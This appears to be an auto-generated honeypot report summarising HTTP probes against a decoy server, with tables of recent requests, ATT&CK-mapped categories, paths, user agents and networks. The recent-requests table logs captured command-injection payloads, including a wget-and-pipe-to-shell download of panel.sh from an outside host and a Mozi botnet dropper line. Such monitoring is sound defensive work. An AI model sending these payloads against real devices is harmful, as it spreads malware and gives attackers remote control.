Live data from [http-honeypot](https://github.com/eduardoklein/http-honeypot), updated every hour.
Source addresses are cut to their network. Request bodies and headers are not listed.

# Honeypot report

Requests: 770. Unreadable lines: 0.

## Bait chain

Networks that requested `/.env`: 3. Networks that sent the bait password: 0 (none).

## Latest requests

| Time (UTC) | Network | Method | Path | Category |
|---|---|---|---|---|
| 2027-01-01T04:37:27 | 192.248.150.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T04:35:55 | 199.58.180.0/24 | `GET` | `/shell?cd+/tmp;wget+http://78.154.103.x:13751/panel.sh+-O-?+sh` | Command injection |
| 2027-01-01T04:35:21 | 153.117.13.0/24 | `` | `27;wget%20http://%s:%d/Mozi.m%20-O%20->%20/tmp/Mozi.m;chmod%20777%20/tmp/Mozi.m;` | Command injection |
| 2027-01-01T04:33:21 | 52.248.43.0/24 | `GET` | `/druid/index.html` | Self-identified scanner |
| 2027-01-01T04:02:49 | 20.65.169.0/24 | `GET` | `/` | Self-identified scanner |
| 2027-01-01T03:42:48 | 66.228.40.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T03:30:57 | 201.79.158.0/24 | `GET` | `/favicon.ico` | Home page visit |
| 2027-01-01T03:30:57 | 201.79.158.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T03:20:36 | 124.174.63.0/24 | `GET` | `/api/v1/version` | Product fingerprinting |
| 2027-01-01T03:20:35 | 124.174.63.0/24 | `GET` | `/@vite/client` | Product fingerprinting |
| 2027-01-01T03:05:35 | 106.63.7.0/24 | `GET` | `/nms_probe_189542.aspx` | Other scan |
| 2027-01-01T03:05:34 | 106.63.7.0/24 | `POST` | `/` | Home page visit |
| 2027-01-01T02:55:33 | 35.210.238.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T02:50:58 | 172.236.228.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T02:40:50 | 45.79.207.0/24 | `` | `????u???q??/???q&,8?????????1????4b?7*???C?????/?+???????????` | TLS on the HTTP port |
| 2027-01-01T02:38:57 | 167.172.42.0/24 | `GET` | `/favicon.ico` | Home page visit |
| 2027-01-01T02:38:57 | 167.172.42.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T02:10:08 | 190.2.145.0/24 | `GET` | `/admin/assets/images/support.png` | CMS or admin probe |
| 2027-01-01T02:10:08 | 190.2.145.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T02:10:03 | 190.2.145.0/24 | `GET` | `/admin/config.php` | CMS or admin probe |

## Attack categories

| Category (ATT&CK) | Requests |
|---|---|
| Secret hunting (T1552.001) | 208 |
| Other scan (T1595) | 154 |
| Home page visit (T1595) | 136 |
| CMS or admin probe (T1595.003) | 68 |
| Self-identified scanner (T1595) | 62 |
| Product fingerprinting (T1595.002) | 46 |
| TLS on the HTTP port (T1595) | 39 |
| Other protocol probe (T1595) | 30 |
| MCP server probe (T1595.003) | 12 |
| RDP probe (T1595) | 6 |
| Command injection (T1190) | 4 |
| Open proxy check (T1090) | 3 |
| Path traversal (T1190) | 2 |

## Top paths

| Path | Requests |
|---|---|
| `/` | 159 |
| `/boaform/adminformLogout//boaform/admin/login.asp` | 24 |
| `/favicon.ico` | 24 |
| `/api/v1/version` | 10 |
| `/@vite/client` | 8 |
| `/.env` | 7 |
| `????` | 6 |
| `/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest` | 4 |
| `/admin/config.php` | 4 |
| `/api/mcp` | 3 |
| `/mcp/` | 3 |
| `/mcp` | 3 |
| `/sse` | 3 |
| `/robots.txt` | 3 |
| `/cgi-bin/luci/;stok=/locale?form=country` | 2 |

## Top user agents

| User agent | Requests |
|---|---|
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)` | 413 |
| `-` | 100 |
| `Mozilla/5.0` | 51 |
| `Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/537.36 (KHTML, like Gec` | 35 |
| `Mozilla/5.0 zgrab/0.x` | 27 |
| `Mozilla/5.0 (compatible; Infrawatch/1.0; +https://infrawat.ch/)` | 23 |
| `Go-http-client/1.1` | 10 |
| `Mozilla/5.0 (compatible; AssetCollector/0.1)` | 10 |
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126` | 8 |
| `Mozilla/5.0 (compatible; GenomeCrawlerd/1.0; +https://www.nokia.com/genomecrawle` | 8 |
| `xfa1` | 8 |
| `Hello from Palo Alto Networks, find out more about our scans in https://docs-cor` | 7 |
| `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/15` | 6 |
| `Mozilla/5.0 (compatible; Odin; https://docs.getodin.com/)` | 5 |
| `Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:71.0) Gecko/20100101 Firefox/71.0` | 4 |

## Top source networks

| Network | Requests |
|---|---|
| 130.12.182.0/24 | 382 |
| 134.122.66.0/24 | 36 |
| 172.236.228.0/24 | 12 |
| 47.242.74.0/24 | 10 |
| 216.180.246.0/24 | 9 |
| 149.245.192.0/24 | 9 |
| 106.75.65.0/24 | 8 |
| 190.2.145.0/24 | 8 |
| 64.205.72.0/24 | 7 |
| 2.57.17.0/24 | 7 |
| 103.170.40.0/24 | 7 |
| 172.104.11.0/24 | 7 |
| 193.176.31.0/24 | 7 |
| 3.129.187.0/24 | 6 |
| 2.26.172.0/24 | 6 |

## Requests per day

| Day | Requests |
|---|---|
| 2026-12-31 | 652 |
| 2026-12-30 | 72 |
| 2027-01-01 | 46 |

